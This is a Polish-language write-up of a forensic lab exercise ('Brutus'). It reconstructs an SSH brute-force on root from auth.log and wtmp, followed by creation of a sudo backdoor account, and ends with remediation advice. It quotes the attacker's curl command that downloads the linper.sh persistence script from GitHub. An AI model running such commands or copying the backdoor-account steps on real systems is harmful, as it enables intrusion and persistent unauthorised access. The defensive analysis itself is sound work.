# Brutus — write-up zadania

## 1. Wypakowanie archiwum

1. Archiwum jest typu zip, ale użyto nowoczesnego szyfrowania AES (Advanced Encryption Standard) zamiast starszego ZipCrypto, przez co polecenie `unzip` nie jest w stanie poprawnie rozpakować archiwum (błąd 99)

   ![Błąd unsupported compression method 99 podczas rozpakowywania ZIP](Images/Pasted%20image%2020261202104317.png)

2. Należy zastosować nowszy standard 7zip, który obsługuje obecne algorytmy szyfrujące oraz pozwala na większą kompresję danych w porównaniu do zip. 7zip potrafi również rozpakowywać archiwa zip. Opcja `x` zachowuje strukturę katalogów z archiwum.

   ![Poprawne rozpakowanie archiwum za pomocą 7z](Images/Pasted%20image%2020261202103154.png)

3. Odczytujemy zawartość pliku binarnego `wtmp` za pomocą skryptu z zadania. `TZ=UTC` ustawia czas wyświetlany przez skrypt na UTC (ważne żeby zachować prawidłową linię czasu). `column -t -s $'\t'` poprawia nam formatowanie kolumn tak, aby plik był bardziej czytelny.

   ![Odczyt historii sesji z pliku wtmp w strefie UTC](Images/Pasted%20image%2020261202105341.png)

## 2. Właściwe ćwiczenie ~ udany atak typu *Brute Force*, utworzenie użytkownika, pobranie skryptu z Internetu

1. W pliku `auth.log` widzimy historię połączeń z zakresu od `Mar  6 06:18:01` do `Mar  6 06:41:01`. Jeśli wiemy, że przeprowadzono atak typu *Brute Force* powinniśmy szukać wielu nieudanych prób logowania pochodzących z jednego hosta w krótkim okresie czasu:

   ![Nieudane próby logowania SSH w auth.log](Images/Pasted%20image%2020261202110842.png)

   Na screenie widać wiele prób logowania w ciągu jednej sekundy o godz. 6:31 z hosta o adresie IP `65.2.151.68`.

2. Host próbował jeszcze przez kilka kolejnych sekund, aż w końcu udało mu się zalogować na konto `root`

   **Screen z logów uwierzytelniania:**

   ![Udane logowanie SSH na konto root i utworzenie sesji 34](Images/Pasted%20image%2020261202111511.png)

   **Screen z logów sesji:**

   ![Nagłówki kolumn historii sesji wtmp](Images/Pasted%20image%2020261202112333.png)

   ![Wpis wtmp potwierdzający sesję użytkownika root](Images/Pasted%20image%2020261202112219.png)

3. Sesje logowania przez SSH są monitorowane. Po zalogowaniu się przypisywany jest im numer sesji. W tym przypadku numer sesji to `34` co widać na screenie z logów uwierzytelniania.

4. Atakujący dodał nową grupę oraz nowego użytkownika (z hasłem) z wysokimi uprawnieniami jako metoda persystancji - utrzymania się w systemie (był zalogowany jako `root`, więc mógł to zrobić)

   ![Utworzenie grupy i użytkownika cyberjunkie](Images/Pasted%20image%2020261202113025.png)

   **Dodanie do grupy `sudo`(najwyższe uprawnienia w systemie)**

   ![Dodanie użytkownika cyberjunkie do grupy sudo](Images/Pasted%20image%2020261202113051.png)

   Jest to metoda persystancji sklasyfikowana jako `T1136.001` przez *MITRE ATT&CK*. `T1136` odpowiada za utworzenie konta, `.001` oznacza użytkownika lokalnego.

5. Po udanym utworzeniu użytkownika, atakujący może przenieść się na nowe konto.

   **Wylogowanie z konta `root`:**

   ![Zakończenie sesji użytkownika root](Images/Pasted%20image%2020261202114943.png)

   **Zalogowanie na nowe konto `cyberjunkie`:**

   ![Udane logowanie SSH użytkownika cyberjunkie](Images/Pasted%20image%2020261202115037.png)

   **Screen z logów sesji:**

   ![Historia przejścia z sesji root na konto cyberjunkie](Images/Pasted%20image%2020261202115607.png)

6. Atakujący wykorzystuje nowe konto (z wysokimi uprawnieniami), aby pobrać z Internetu skrypt za pomocą komendy `curl`

   ![Pobranie skryptu linper.sh za pomocą curl](Images/Pasted%20image%2020261202115840.png)

   **Komenda (ze screena):** `COMMAND=/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh`

7. W takiej sytuacji administrator powinien jak najszybciej usunąć użytkownika `cyberjunkie` oraz zmienić hasło do konta głównego `root` (nowe hasło powinno być długie i trudne, tak aby zabezpieczyć się na przyszłość przed atakiem typu *Brute Force*, dobrym rozwiązaniem jest menadżer haseł, który może nam takie trudne i długie hasło wygenerować)
